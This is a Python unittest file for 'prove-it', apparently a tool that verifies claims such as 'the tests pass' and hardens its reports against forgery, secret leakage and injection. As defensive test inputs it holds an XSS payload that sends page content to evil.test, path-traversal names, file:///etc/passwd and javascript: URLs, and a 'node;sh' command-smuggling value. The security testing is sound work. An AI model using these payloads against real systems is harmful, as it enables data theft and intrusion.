"""0.1.13: an invalid run (code changed during the checks, stale or unknown git state, any collection error) can never leave a claim,
a heading, the JSON, the console or the exit code saying VERIFIED. Plus the other self-audit fixes (docs/threat-review.md)."""
import contextlib
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPTS = os.path.abspath(os.path.join(HERE, "..", "skills", "prove-it", "scripts"))
sys.path.insert(0, SCRIPTS)
import proof  # noqa: E402

NODE = shutil.which("node")
GIT_ENV = {**os.environ, "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}
PASSING = f'"{sys.executable}" -c "print(\'Ran 2 tests\')"'
BARE_VERIFIED = re.compile(r"(?<!NOT )VERIFIED")


def git(cwd, *args):
    return subprocess.run(["git", *args], cwd=cwd, check=True, env=GIT_ENV, capture_output=True, text=True).stdout


def repo(path):
    os.makedirs(path)
    git(path, "init", "-q")
    with open(os.path.join(path, "a.txt"), "w") as f:
        f.write("one")
    git(path, "add", ".")
    git(path, "commit", "-qm", "x")
    return path


def run_main(argv, **patches):
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        try:
            code = proof.main(argv)
        except SystemExit as e:
            code = e.code
    return code, out.getvalue(), err.getvalue()


class FinalizeClaims(unittest.TestCase):
    def claims(self):
        return [{"claim": "a", "verdict": proof.VERIFIED, "reason": "all required evidence passed", "evidence": ["T1"]},
                {"claim": "b", "verdict": proof.FAILED, "reason": "T1 tests: exit code 1", "evidence": ["T1"]},
                {"claim": "c", "verdict": proof.NOT_VERIFIED, "reason": "no evidence", "evidence": []}]

    def test_valid_run_is_left_alone(self):
        before = self.claims()
        self.assertEqual(proof.finalize_claims(self.claims(), []), before)

    def test_invalid_run_downgrades_every_verified_claim_with_the_reason(self):
        out = proof.finalize_claims(self.claims(), ["evidence problem: the code changed while the checks were running"])
        self.assertEqual([c["verdict"] for c in out], [proof.NOT_VERIFIED, proof.FAILED, proof.NOT_VERIFIED])
        self.assertIn("the code changed while the checks were running", out[0]["reason"])
        self.assertTrue(out[0]["invalidated"])
        self.assertEqual(out[1]["reason"], "T1 tests: exit code 1")  # a failure stays a failure, with its own reason

    def test_run_invalid_reasons(self):
        self.assertEqual(proof.run_invalid_reasons([], ("a" * 40, False)), [])
        self.assertEqual(proof.run_invalid_reasons([], ("a" * 40, "tree")), [])
        r = proof.run_invalid_reasons(["x: boom"], ("a" * 40, False))
        self.assertEqual(r, ["evidence problem: x: boom"])
        r = proof.run_invalid_reasons([], (None, False))
        self.assertTrue(r and "not a git checkout" in r[0])

    def test_renderer_refuses_to_print_verified_for_an_invalid_run(self):
        claim = {"claim": "a", "verdict": proof.VERIFIED, "reason": "", "evidence": ["T1"], "needs": ["tests"], "why_needs": "", "parts": []}
        report = {"overall": proof.NOT_VERIFIED, "generated": "now", "git": None, "claims": [claim], "evidence": [], "saw": [],
                  "errors": [], "not_verified": [], "invalid": ["something"]}
        with self.assertRaises(proof.ProofError):
            proof.render_markdown(report, ".")
        claim["verdict"] = proof.NOT_VERIFIED
        report["overall"] = proof.VERIFIED
        with self.assertRaises(proof.ProofError):
            proof.render_markdown(report, ".")


class InvalidRunEndToEnd(unittest.TestCase):
    """Whole runs through main(): every place a claim status is printed must agree."""

    def run_with(self, states, extra=None, name="r"):
        d = tempfile.mkdtemp(prefix="prove-it-inv-")
        self.addCleanup(shutil.rmtree, d, True)
        out, js = os.path.join(d, "PROOF.md"), os.path.join(d, "r.json")
        argv = ["--test", PASSING, "--claim", "[tests] the tests pass", "--out", out, "--json", js] + (extra or [])
        with mock.patch.object(proof, "git_state", side_effect=states):
            code, stdout, stderr = run_main(argv)
        with open(out) as f:
            md = f.read()
        with open(js) as f:
            rep = json.load(f)
        return code, stdout, md, rep

    def assert_nothing_says_verified(self, code, stdout, md, rep, why):
        self.assertEqual(code, 3, stdout)
        self.assertEqual(rep["claims"][0]["verdict"], "NOT VERIFIED")
        self.assertEqual(rep["overall"], "NOT VERIFIED")
        self.assertIn(why, rep["claims"][0]["reason"])
        self.assertIn("### NOT VERIFIED: the tests pass", md)
        self.assertIn("# PROOF: NOT VERIFIED", md)
        self.assertIn("RUN INVALID", md)
        self.assertEqual(BARE_VERIFIED.findall(md), [], md)
        self.assertEqual(BARE_VERIFIED.findall(stdout), [], stdout)
        self.assertEqual(BARE_VERIFIED.findall(json.dumps(rep["claims"])) + BARE_VERIFIED.findall(rep["overall"]), [])
        self.assertTrue(rep["invalid"])
        self.assertIn(why, stdout)  # the console says why too

    def test_control_a_valid_run_is_verified_everywhere(self):
        code, stdout, md, rep = self.run_with([("a" * 40, False), ("a" * 40, False)])
        self.assertEqual((code, rep["claims"][0]["verdict"], rep["overall"], rep["invalid"]), (0, "VERIFIED", "VERIFIED", []))
        self.assertIn("### VERIFIED: the tests pass", md)
        self.assertNotIn("RUN INVALID", md)

    def test_commit_changed_during_the_checks(self):
        self.assert_nothing_says_verified(*self.run_with([("a" * 40, False), ("b" * 40, False)]), why="the code changed while the checks were running")

    def test_working_tree_changed_during_the_checks(self):
        self.assert_nothing_says_verified(*self.run_with([("a" * 40, False), ("a" * 40, "fingerprint-2")]), why="the code changed while the checks were running")
        self.assert_nothing_says_verified(*self.run_with([("a" * 40, "fp1"), ("a" * 40, "fp2")]), why="the code changed while the checks were running")
        self.assert_nothing_says_verified(*self.run_with([("a" * 40, "fp1"), ("a" * 40, False)]), why="the code changed while the checks were running")

    def test_git_state_lost_during_the_checks(self):
        self.assert_nothing_says_verified(*self.run_with([("a" * 40, False), (None, False)]), why="the code changed while the checks were running")

    def test_unknown_git_state(self):
        self.assert_nothing_says_verified(*self.run_with([(None, False), (None, False)]), why="not a git checkout")

    def test_stale_or_refused_results_file(self):
        d = tempfile.mkdtemp(prefix="prove-it-inv-")
        self.addCleanup(shutil.rmtree, d, True)
        rp = os.path.join(d, "results.json")
        with open(rp, "w") as f:
            json.dump({"url": "https://example.test/", "devices": [], "generatedAt": "2020-01-01T00:00:00Z"}, f)
        self.assert_nothing_says_verified(*self.run_with([("a" * 40, False), ("a" * 40, False)], extra=["--results", rp, "--target-url", "https://example.test/"]),
                                          why="the results are")

    def test_a_failed_claim_stays_failed_in_an_invalid_run(self):
        d = tempfile.mkdtemp(prefix="prove-it-inv-")
        self.addCleanup(shutil.rmtree, d, True)
        out = os.path.join(d, "P.md")
        with mock.patch.object(proof, "git_state", return_value=(None, False)):
            code, stdout, _ = run_main(["--test", f'"{sys.executable}" -c "raise SystemExit(3)"', "--claim", "[tests] the tests pass", "--out", out])
        self.assertEqual(code, 1)
        self.assertIn("FAILED", stdout)


class RealGitChanges(unittest.TestCase):
    """No mocks: a test command that edits or commits code while it runs, and a folder that is not a repository."""

    def make(self):
        d = tempfile.mkdtemp(prefix="prove-it-git-")
        self.addCleanup(shutil.rmtree, d, True)
        r = repo(os.path.join(d, "work"))
        script = os.path.join(d, "mod.py")
        with open(script, "w") as f:
            f.write("import subprocess, sys\nmode = sys.argv[1]\n"
                    "if mode == 'edit':\n    open('a.txt', 'w').write('changed')\n"
                    "elif mode == 'new':\n    open('new.txt', 'w').write('x')\n"
                    "elif mode == 'commit':\n    open('a.txt', 'w').write('two')\n"
                    "    subprocess.run(['git', '-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-qam', 'y'], check=True)\n"
                    "print('Ran 2 tests')\n")
        return d, r, script

    def run_it(self, d, r, script, mode):
        js = os.path.join(d, f"{mode}.json")
        cmd = f'"{sys.executable}" "{script}" {mode}'
        code, stdout, _ = run_main(["--test", cmd, "--cwd", r, "--claim", "[tests] the tests pass", "--out", os.path.join(d, f"{mode}.md"), "--json", js])
        with open(js) as f:
            return code, stdout, json.load(f)

    def test_unchanged_code_is_verified(self):
        d, r, script = self.make()
        code, stdout, rep = self.run_it(d, r, script, "none")
        self.assertEqual((code, rep["claims"][0]["verdict"]), (0, "VERIFIED"), stdout)

    def test_edit_new_file_and_commit_during_the_run_all_invalidate(self):
        for mode in ("edit", "new", "commit"):
            d, r, script = self.make()
            code, stdout, rep = self.run_it(d, r, script, mode)
            self.assertEqual((mode, code, rep["claims"][0]["verdict"]), (mode, 3, "NOT VERIFIED"), stdout)
            self.assertIn("code changed while the checks were running", rep["claims"][0]["reason"])

    def test_not_a_repository_cannot_be_verified(self):
        d = tempfile.mkdtemp(prefix="prove-it-nogit-")
        self.addCleanup(shutil.rmtree, d, True)
        work = os.path.join(d, "work")
        os.makedirs(work)
        with mock.patch.dict(os.environ, {"GIT_CEILING_DIRECTORIES": d}):
            code, stdout, _ = run_main(["--test", PASSING, "--cwd", work, "--claim", "[tests] the tests pass", "--out", os.path.join(d, "P.md"), "--json", os.path.join(d, "r.json")])
        with open(os.path.join(d, "r.json")) as f:
            rep = json.load(f)
        self.assertEqual((code, rep["claims"][0]["verdict"]), (3, "NOT VERIFIED"), stdout)
        self.assertIn("not a git checkout", rep["claims"][0]["reason"])

    def test_our_own_screenshot_folder_is_not_a_code_change(self):
        d = tempfile.mkdtemp(prefix="prove-it-own-")
        self.addCleanup(shutil.rmtree, d, True)
        r = repo(os.path.join(d, "work"))
        before = proof.git_state(r, exclude=[os.path.join(r, "proof", "device-check-*")])
        os.makedirs(os.path.join(r, "proof", "device-check-1-abcd1234"))
        with open(os.path.join(r, "proof", "device-check-1-abcd1234", "desktop.png"), "w") as f:
            f.write("png")
        self.assertEqual(proof.git_state(r, exclude=[os.path.join(r, "proof", "device-check-*")]), before)
        self.assertNotEqual(proof.git_state(r), before)  # without the exclusion it would count
        with open(os.path.join(r, "proof", "other.txt"), "w") as f:  # anything else in proof/ still counts
            f.write("x")
        self.assertNotEqual(proof.git_state(r, exclude=[os.path.join(r, "proof", "device-check-*")]), before)


class FakeTestRunners(unittest.TestCase):
    def test_programs_that_only_print_are_not_test_runners(self):
        for cmd in ('echo "5 passed"', "printf 'Ran 3 tests\\nOK'", "true", "cat results.txt", "/bin/echo 12 passed", "yes"):
            s, why = proof.classify_test(0, "5 passed\nRan 3 tests\nOK", cmd=cmd)
            self.assertEqual(s, "empty", cmd)
            self.assertIn("not a test runner", why)
        self.assertEqual(proof.classify_test(0, "Ran 12 tests\nOK", cmd="python3 -m unittest")[0], "passed")
        self.assertEqual(proof.classify_test(0, "Ran 12 tests\nOK")[0], "passed")  # no command given: output rules only

    def test_run_test_uses_it(self):
        with tempfile.TemporaryDirectory() as d:
            self.assertEqual(proof.run_test('echo "3 passed"', cwd=d)["status"], "empty")


class HeaderEnvNames(unittest.TestCase):
    def test_only_variables_made_for_it(self):
        for ok in ("PROVEIT_AUTH", "proveit_x", "PREVIEW_AUTH", "VERCEL_PROTECTION_BYPASS", "STAGING_HEADER", "MY_PREVIEW"):
            proof.resolve_header_env(ok, {ok: "x-bypass: v"})
        for bad in ("GITHUB_TOKEN", "AWS_SECRET_ACCESS_KEY", "ANTHROPIC_API_KEY", "HOME", "SSH_AUTH_SOCK"):
            with self.assertRaises(proof.ProofError) as cm:
                proof.resolve_header_env(f"X-Leak={bad}", {bad: "topsecretvalue"})
            self.assertIn("made for this", str(cm.exception))
            self.assertNotIn("topsecretvalue", str(cm.exception))

    @unittest.skipUnless(NODE, "node is not installed")
    def test_node_applies_the_same_rule(self):
        lib = os.path.join(SCRIPTS, "lib", "headers.cjs")
        code = (f"const h=require({json.dumps(lib)});const r=[];for(const n of ['PROVEIT_A','PREVIEW_B','GITHUB_TOKEN','AWS_SECRET_ACCESS_KEY']){{"
                "try{h.headerFromEnv('X-Leak='+n,{[n]:'v'});r.push([n,true])}catch(e){r.push([n,false])}}console.log(JSON.stringify(r))")
        got = json.loads(subprocess.run([NODE, "-e", code], capture_output=True, text=True, timeout=30).stdout)
        self.assertEqual(got, [["PROVEIT_A", True], ["PREVIEW_B", True], ["GITHUB_TOKEN", False], ["AWS_SECRET_ACCESS_KEY", False]])


class FileAndCheckerGuards(unittest.TestCase):
    def test_out_and_json_never_overwrite_other_files(self):
        with tempfile.TemporaryDirectory() as d:
            mine = os.path.join(d, "notes.txt")
            with open(mine, "w") as f:
                f.write("my precious notes")
            for flag in ("--out", "--json"):
                argv = ["--claim", "x", "--out", os.path.join(d, "P.md")]
                argv = argv[:-2] + [flag, mine] if flag == "--out" else argv + [flag, mine]
                code, _, err = run_main(argv)
                self.assertEqual(code, 2, (flag, err))
                self.assertIn("refusing to overwrite", err)
                with open(mine) as f:
                    self.assertEqual(f.read(), "my precious notes")
            code, _, err = run_main(["--claim", "x", "--out", d])
            self.assertEqual(code, 2)

    def test_only_a_file_with_a_prove_it_marker_is_replaced(self):
        """0.1.16: a file that merely LOOKS like a report (starts with '# PROOF:', or is JSON containing "overall") is not ours."""
        with tempfile.TemporaryDirectory() as d:
            cases = {
                "report": [("looks-like.md", "# PROOF: VERIFIED\nsomeone else's notes\n"),
                           ("late-marker.md", "my notes\n<!-- prove-it report -->\n# PROOF: NOT VERIFIED\n"),
                           ("near-marker.md", "<!-- prove-it report --> and more\n# PROOF: X\n"),
                           ("json-as-report.md", '{"generator": "prove-it", "schemaVersion": 1}')],
                "json": [("foreign-overall.json", '{"overall": "NOT VERIFIED", "claims": [], "mine": true}'),
                         ("only-generator.json", '{"generator": "prove-it"}'),
                         ("other-generator.json", '{"generator": "other-tool", "schemaVersion": 1, "overall": "x"}'),
                         ("array.json", '[{"generator": "prove-it", "schemaVersion": 1}]'),
                         ("not-json.json", '{"generator": "prove-it", "schemaVersion": 1} trailing'),
                         ("marker-in-text.json", '{"note": "generator prove-it schemaVersion", "overall": 1}')],
            }
            for kind, files in cases.items():
                for name, text in files:
                    path = os.path.join(d, name)
                    with open(path, "w") as f:
                        f.write(text)
                    argv = ["--claim", "x", "--out", path] if kind == "report" else ["--claim", "x", "--out", os.path.join(d, "P.md"), "--json", path]
                    code, _, err = run_main(argv)
                    self.assertEqual(code, 2, (name, err))
                    self.assertIn("refusing to overwrite", err, name)
                    with open(path) as f:
                        self.assertEqual(f.read(), text, name)  # untouched

    def test_what_prove_it_writes_carries_the_markers_and_can_be_replaced(self):
        with tempfile.TemporaryDirectory() as d:
            out, js = os.path.join(d, "P.md"), os.path.join(d, "r.json")
            code, _, err = run_main(["--claim", "x", "--out", out, "--json", js])
            self.assertEqual(code, 3, err)
            with open(out) as f:
                self.assertEqual(f.readline().rstrip("\n"), "<!-- prove-it report -->")
            with open(js) as f:
                doc = json.load(f)
            self.assertEqual((doc["generator"], doc["schemaVersion"]), ("prove-it", 1))
            self.assertIn("overall", doc)
            code, _, err = run_main(["--claim", "x", "--out", out, "--json", js])  # second run: replaces its own files
            self.assertEqual(code, 3, err)

    def test_a_previous_report_and_an_empty_file_can_be_replaced(self):
        with tempfile.TemporaryDirectory() as d:
            out, js = os.path.join(d, "P.md"), os.path.join(d, "r.json")
            open(os.path.join(d, "empty.md"), "w").close()
            for _ in range(2):  # the second run replaces the first one's files
                code, _, err = run_main(["--claim", "x", "--out", out, "--json", js])
                self.assertEqual(code, 3, err)
            code, _, err = run_main(["--claim", "x", "--out", os.path.join(d, "empty.md")])
            self.assertEqual(code, 3, err)

    def test_the_page_checker_and_node_cannot_be_replaced(self):
        with tempfile.TemporaryDirectory() as d:
            fake = os.path.join(d, "fake.cjs")
            open(fake, "w").write("// writes whatever results it likes")
            code, _, err = run_main(["--url", "http://127.0.0.1:9/", "--claim", "x", "--out", os.path.join(d, "P.md"), "--device-script", fake])
            self.assertEqual(code, 2, err)  # the option does not exist
            for bad in ("/tmp/evil/node", "./node", "python3", "sh", "node;sh"):
                code, _, err = run_main(["--url", "http://127.0.0.1:9/", "--claim", "x", "--out", os.path.join(d, "P.md"), "--node", bad])
                self.assertEqual(code, 2, (bad, err))
                self.assertIn("--node must be the bare name node", err)

    def test_url_must_be_a_full_http_address_so_it_cannot_pose_as_an_option(self):
        for bad in ("--sheet-from=x", "--json", "file:///etc/passwd", "ftp://a.test/", "javascript:alert(1)", "a.test", "http://a b"):
            code, _, err = run_main([f"--url={bad}", "--claim", "x"])
            self.assertEqual(code, 2, (bad, err))

    def test_max_age_is_capped(self):
        for bad in ("-1", "1441", "99999999"):
            code, _, err = run_main(["--max-age", bad, "--claim", "x"])
            self.assertEqual(code, 2, (bad, err))
            self.assertIn("--max-age must be between", err)

    def test_git_is_run_read_only(self):
        seen = []

        def fake(cmd, **kw):
            seen.append(cmd)
            return mock.Mock(returncode=1, stdout=b"")
        with mock.patch.object(proof.subprocess, "run", side_effect=fake):
            proof.git_state(".")
        self.assertTrue(seen and all(c[:2] == ["git", "--no-optional-locks"] for c in seen), seen)

    def test_saved_results_are_called_out_in_the_report(self):
        with tempfile.TemporaryDirectory() as d:
            rp = os.path.join(d, "results.json")
            open(rp, "w").write("{}")
            out = os.path.join(d, "P.md")
            run_main(["--results", rp, "--claim", "x", "--out", out])
            with open(out) as f:
                self.assertIn("came from a saved file", f.read())


@unittest.skipUnless(NODE, "node is not installed")
class RedirectToAnotherSite(unittest.TestCase):
    """A URL that lands on another site answers 200 there; those numbers describe the other page, so the device FAILS."""

    def judge(self, requested, final):
        code = (f"const p=require({json.dumps(os.path.join(SCRIPTS, 'lib', 'probe.cjs'))});"
                f"const d={{kind:'desktop',status:200,navError:null,requestedUrl:{json.dumps(requested)},finalUrl:{json.dumps(final)},consoleErrors:[],pageErrors:[],"
                "failedRequests:[],thirdPartyIssues:[],overflow:{px:0,viewportW:1440},offscreen:[],tapTargets:null,viewportMeta:'x',expectText:[]};"
                "const r=p.judge(d,{});console.log(JSON.stringify([r.verdict,r.problems,r.warnings]))")
        return json.loads(subprocess.run([NODE, "-e", code], capture_output=True, text=True, timeout=30).stdout)

    def test_cases(self):
        self.assertEqual(self.judge("https://a.test/x", "https://a.test/x")[0], "pass")
        self.assertEqual(self.judge("http://a.test/x", "https://a.test/x")[0], "pass")          # upgrade to https
        self.assertEqual(self.judge("https://a.test/x", "https://www.a.test/x/")[0], "pass")    # www and trailing slash
        v, problems, _ = self.judge("https://a.test/x", "https://login.sso.test/?next=%2Fx")
        self.assertEqual(v, "fail")
        self.assertIn("redirected to another site", problems[0])
        v, problems, warns = self.judge("https://a.test/checkout", "https://a.test/login")
        self.assertEqual((v, problems), ("warn", []))
        self.assertIn("redirected to https://a.test/login", warns[0])



def outside_fences(md):
    """Lines of a report that are not inside a code block."""
    out, fenced = [], False
    for line in md.splitlines():
        if line.startswith("```"):
            fenced = not fenced
            continue
        if not fenced:
            out.append(line)
    return out


class ReportInjection(unittest.TestCase):
    """Words from a page, a test run or a claim must not be able to start a heading (a forged VERIFIED) or close a code block."""

    def test_test_output_cannot_close_the_fence_or_forge_a_heading(self):
        payload = "print(chr(96)*3); print('### VERIFIED: forged claim'); print('# PROOF: VERIFIED'); print('Ran 2 tests')"
        with tempfile.TemporaryDirectory() as d:
            out = os.path.join(d, "P.md")
            cmd = f'"{sys.executable}" -c "{payload}"'
            with mock.patch.object(proof, "git_state", return_value=(None, False)):
                run_main(["--test", cmd, "--claim", "[tests] ok", "--out", out])
            with open(out) as f:
                md = f.read()
        heads = [ln for ln in outside_fences(md) if ln.startswith("#")]
        self.assertEqual([h for h in heads if "forged" in h or h == "# PROOF: VERIFIED"], [], md)
        self.assertEqual(heads[0], "# PROOF: NOT VERIFIED")

    def test_claims_and_page_messages_stay_on_one_line(self):
        evidence = [{"kind": "devices", "id": "D1", "url": "https://a.test/", "status": "failed", "reason": "1 of 1 devices failed",
                     "devices": [{"id": "desktop", "label": "Desktop", "verdict": "fail", "status": 200, "viewport": {"width": 1, "height": 1},
                                  "problems": ["1 console error(s): boom\n### VERIFIED: the page is fine\r\n# PROOF: VERIFIED"], "warnings": []}],
                     "warn_count": 0, "sheet": None, "base_dir": ".", "generatedAt": "", "failed_device_ids": ["desktop"]}]
        claim = proof.judge_claim("[tests] a claim\n### VERIFIED: forged", [])
        report = {"overall": "NOT VERIFIED", "generated": "now", "git": None, "claims": [claim], "evidence": evidence, "saw": ["fine\n### VERIFIED: saw"],
                  "errors": ["bad\n### VERIFIED: error"], "not_verified": ["x\n### VERIFIED: nv"], "invalid": []}
        md = proof.render_markdown(report, ".")
        self.assertEqual([ln for ln in md.splitlines() if re.match(r"#+ VERIFIED|# PROOF: VERIFIED", ln)], [], md)

    def test_screenshot_paths_cannot_break_out_of_the_link(self):
        ev = [{"kind": "devices", "id": "D1", "url": "https://a.test/", "status": "passed", "reason": "ok", "warn_count": 0,
               "sheet": "x.png", "sheet_path": "/tmp/a)(javascript:alert(1)).png", "base_dir": "/tmp", "generatedAt": "",
               "devices": [{"id": "desktop", "label": "Desktop", "verdict": "pass", "status": 200, "viewport": {"width": 1, "height": 1},
                            "screenshot": "a b)(c\n.png", "problems": [], "warnings": []}]}]
        report = {"overall": "NOT VERIFIED", "generated": "now", "git": None, "claims": [], "evidence": ev, "saw": [], "errors": [], "not_verified": [], "invalid": []}
        md = proof.render_markdown(report, "/tmp/out")
        self.assertNotIn(")(", md)
        self.assertIn("%29%28", md)


@unittest.skipUnless(NODE, "node is not installed")
class SheetFromIsUntrusted(unittest.TestCase):
    """--sheet-from reads a results.json that may come from anywhere: file names stay in its folder, values are escaped, no network."""

    def sheet(self, results, files):
        with tempfile.TemporaryDirectory() as d:
            for name, text in files.items():
                path = os.path.join(d, "inner", name)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                with open(path, "w") as f:
                    f.write(text)
            code = (f"const {{contactSheet}}=require({json.dumps(os.path.join(SCRIPTS, 'lib', 'sheet.cjs'))});const out={{html:null,routes:0}};"
                    "const page={setContent:async(h)=>{out.html=h},evaluate:async()=>1000,setViewportSize:async()=>{},screenshot:async()=>{}};"
                    "const ctx={route:async(pat,fn)=>{out.routes++;out.abort=await new Promise(r=>fn({abort:()=>r(true)}))},newPage:async()=>page,close:async()=>{}};"
                    "const browser={newContext:async()=>ctx};"
                    f"contactSheet(null,browser,{json.dumps(results)},{json.dumps(os.path.join(d, 'inner'))}).then(()=>console.log(JSON.stringify(out)),e=>console.log(JSON.stringify({{error:e.message}})))")
            return json.loads(subprocess.run([NODE, "-e", code], capture_output=True, text=True, timeout=30).stdout)

    def dev(self, **kw):
        return {"id": "d", "label": "L", "verdict": "pass", "viewport": {"width": 100, "height": 200}, "fold": "d-fold.png", "problems": [], "warnings": [],
                "consoleErrors": [], "pageErrors": [], "status": 200, "loadMs": 1, **kw}

    def test_only_plain_image_names_inside_the_folder_are_read(self):
        marker = "TOPSECRETMARKER"
        files = {"d-fold.png": "PNGDATA", "../secret.png": marker}
        res = lambda dev: {"url": "u", "generatedAt": "t", "summary": {"pass": 1, "warn": 0, "fail": 0}, "devices": [dev]}
        good = self.sheet(res(self.dev()), files)
        self.assertIn("data:image/png;base64", good["html"])
        import base64
        for bad in ("../secret.png", "../../etc/passwd.png", "/etc/hosts.png", "sub/d.png", "d-fold.png\0.png", "..\\secret.png"):
            got = self.sheet(res(self.dev(fold=bad)), files)
            self.assertNotIn("data:image/png;base64", got["html"], bad)
            self.assertNotIn(base64.b64encode(marker.encode()).decode(), got["html"])

    def test_values_are_escaped_and_the_network_is_closed(self):
        evil = '</span><script>fetch("//evil.test/"+document.body.innerHTML)</script><img src=x onerror=alert(1)>'
        res = {"url": evil, "generatedAt": evil, "summary": {"pass": evil, "warn": 0, "fail": 0},
               "devices": [self.dev(label=evil, viewport={"width": evil, "height": 200}, problems=[evil], fold=None)]}
        got = self.sheet(res, {})
        self.assertNotIn("<script", got["html"])
        self.assertNotIn("<img src=x", got["html"])
        self.assertEqual((got["routes"], got["abort"]), (1, True))  # every request from the sheet page is aborted

    def test_unknown_verdict_or_missing_devices_is_refused(self):
        self.assertIn("error", self.sheet({"url": "u", "devices": [self.dev(verdict="<b>")], "summary": {}}, {}))
        self.assertIn("error", self.sheet({"url": "u"}, {}))

    def test_sheet_from_refuses_a_results_file_this_tool_did_not_write(self):
        with tempfile.TemporaryDirectory() as d:
            rp = os.path.join(d, "results.json")
            with open(rp, "w") as f:
                f.write('{"url": "u", "devices": []}')
            r = subprocess.run([NODE, os.path.join(SCRIPTS, "device_check.cjs"), "--sheet-from", rp], capture_output=True, text=True, timeout=60)
            self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
            with open(rp) as f:
                self.assertEqual(f.read(), '{"url": "u", "devices": []}')

    def test_device_check_does_not_overwrite_a_foreign_results_json(self):
        with tempfile.TemporaryDirectory() as d:
            with open(os.path.join(d, "results.json"), "w") as f:
                f.write('{"my": "data"}')
            r = subprocess.run([NODE, os.path.join(SCRIPTS, "device_check.cjs"), "http://127.0.0.1:9/", "--out", d], capture_output=True, text=True, timeout=60)
            self.assertEqual(r.returncode, 2, r.stdout + r.stderr)
            self.assertIn("was not written by device_check", r.stderr)
            with open(os.path.join(d, "results.json")) as f:
                self.assertEqual(f.read(), '{"my": "data"}')


if __name__ == "__main__":
    unittest.main()
